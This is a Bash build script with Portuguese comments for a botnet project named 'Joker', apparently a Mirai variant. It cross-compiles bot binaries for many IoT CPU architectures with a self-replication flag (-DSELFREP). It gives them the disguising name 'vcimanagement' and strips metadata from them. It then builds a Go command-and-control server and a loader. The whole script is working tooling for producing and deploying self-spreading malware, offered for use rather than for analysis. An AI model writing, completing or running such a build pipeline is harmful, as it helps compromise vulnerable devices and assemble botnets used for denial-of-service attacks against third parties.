#!/bin/bash
# ============================================================
# Script para compilar o projeto Joker (bots + CNC)
# Compatível com CentOS, Debian, Ubuntu, WSL
# ============================================================

set -e  # para em caso de erro

# ============================================================
# 1. Configurar PATH para os cross-compilers
# ============================================================
export PATH=$PATH:/etc/xcompile/armv4l/bin
export PATH=$PATH:/etc/xcompile/armv5l/bin
export PATH=$PATH:/etc/xcompile/armv6l/bin
export PATH=$PATH:/etc/xcompile/armv7l/bin
export PATH=$PATH:/etc/xcompile/i586/bin
export PATH=$PATH:/etc/xcompile/m68k/bin
export PATH=$PATH:/etc/xcompile/mips/bin
export PATH=$PATH:/etc/xcompile/mipsel/bin
export PATH=$PATH:/etc/xcompile/powerpc/bin
export PATH=$PATH:/etc/xcompile/sh4/bin
export PATH=$PATH:/etc/xcompile/sparc/bin

# ============================================================
# 2. Configurar Go (se não estiver configurado)
# ============================================================
export GOROOT=/usr/local/go
export GOPATH=$HOME/go
export PATH=$GOROOT/bin:$GOPATH/bin:$PATH

# Verifica se Go está instalado
if ! command -v go &> /dev/null; then
    echo "[!] Go não encontrado. Instale Go 1.22+"
    exit 1
fi

# ============================================================
# 3. Criar diretórios de saída
# ============================================================
mkdir -p release
mkdir -p loader

# ============================================================
# 4. Função para compilar os bots (cross-compile)
# ============================================================
function compile_bot {
    echo "[+] Compilando $1 -> release/$2"
    "$1-gcc" -std=c99 -fcommon $3 bot/*.c \
        -O3 -fomit-frame-pointer -fdata-sections -ffunction-sections \
        -Wl,--gc-sections -o release/"$2" -DMIRAI_BOT_ARCH=\""$1"\"
    "$1-strip" release/"$2" -S --strip-unneeded \
        --remove-section=.note.gnu.gold-version \
        --remove-section=.comment \
        --remove-section=.note \
        --remove-section=.note.gnu.build-id \
        --remove-section=.note.ABI-tag \
        --remove-section=.jcr \
        --remove-section=.got.plt \
        --remove-section=.eh_frame \
        --remove-section=.eh_frame_ptr \
        --remove-section=.eh_frame_hdr 2>/dev/null || true
}

# ============================================================
# 5. Compilar os bots para várias arquiteturas
# ============================================================
echo "========== COMPILANDO BOTS =========="
compile_bot i586 vcimanagement.x86 "-static -DSELFREP"
compile_bot mips vcimanagement.mips "-static -DSELFREP"
compile_bot mipsel vcimanagement.mpsl "-static -DSELFREP"
compile_bot armv4l vcimanagement.arm "-static -DSELFREP"
compile_bot armv5l vcimanagement.arm5 ""
compile_bot armv6l vcimanagement.arm6 "-static -DSELFREP"
compile_bot armv7l vcimanagement.arm7 "-static -DSELFREP"
# compile_bot powerpc vcimanagement.ppc "-static -DSELFREP"   # opcional
# compile_bot sparc vcimanagement.spc "-static -DSELFREP"
# compile_bot m68k vcimanagement.m68k "-static -DSELFREP"
# compile_bot sh4 vcimanagement.sh4 "-static -DSELFREP"

# Compilar para amd64 (nativo) se tiver gcc
if command -v gcc &> /dev/null; then
    echo "[+] Compilando amd64 (nativo)"
    gcc -std=c99 -fcommon bot/*.c -O3 -fomit-frame-pointer -fdata-sections -ffunction-sections -Wl,--gc-sections -o release/vcimanagement.amd64 -DMIRAI_BOT_ARCH=\"amd64\" -static
    strip -S --strip-unneeded --remove-section=.note.gnu.gold-version --remove-section=.comment --remove-section=.note --remove-section=.note.gnu.build-id --remove-section=.note.ABI-tag --remove-section=.jcr --remove-section=.got.plt --remove-section=.eh_frame --remove-section=.eh_frame_ptr --remove-section=.eh_frame_hdr release/vcimanagement.amd64 2>/dev/null || true
fi

# ============================================================
# 6. Compilar o CNC (Go)
# ============================================================
echo "========== COMPILANDO CNC (GO) =========="
if [ -d "cnc" ]; then
    cd cnc
    # Se não houver go.mod, cria
    if [ ! -f "go.mod" ]; then
        go mod init cnc
    fi
    # Baixa dependências
    go get github.com/go-sql-driver/mysql
    go get github.com/mattn/go-shellwords
    # Compila
    go build -o ../cnc_bin .
    cd ..
    echo "[+] CNC compilado: ./cnc_bin"
else
    echo "[!] Pasta 'cnc' não encontrada. Pulando compilação do CNC."
fi

# ============================================================
# 7. Compilar o loader (opcional)
# ============================================================
if [ -d "loader/src" ]; then
    echo "========== COMPILANDO LOADER =========="
    cd loader/src
    # Corrige headers (se necessário)
    for f in *.c; do
        if ! grep -q "#include <unistd.h>" "$f"; then
            sed -i '1i#include <unistd.h>\n#include <arpa/inet.h>\n#include <ctype.h>' "$f"
        fi
    done
    gcc -static -O3 -lpthread -pthread -I. -fcommon *.c -o ../loader 2>/dev/null || echo "[!] Loader compilado com warnings"
    cd ../..
    echo "[+] Loader compilado: ./loader/loader"
fi

# ============================================================
# 8. Listar binários gerados
# ============================================================
echo "========== BINÁRIOS GERADOS =========="
ls -la release/
if [ -f "cnc_bin" ]; then
    echo "CNC: ./cnc_bin"
fi
if [ -f "loader/loader" ]; then
    echo "Loader: ./loader/loader"
fi
echo "Compilação concluída!"
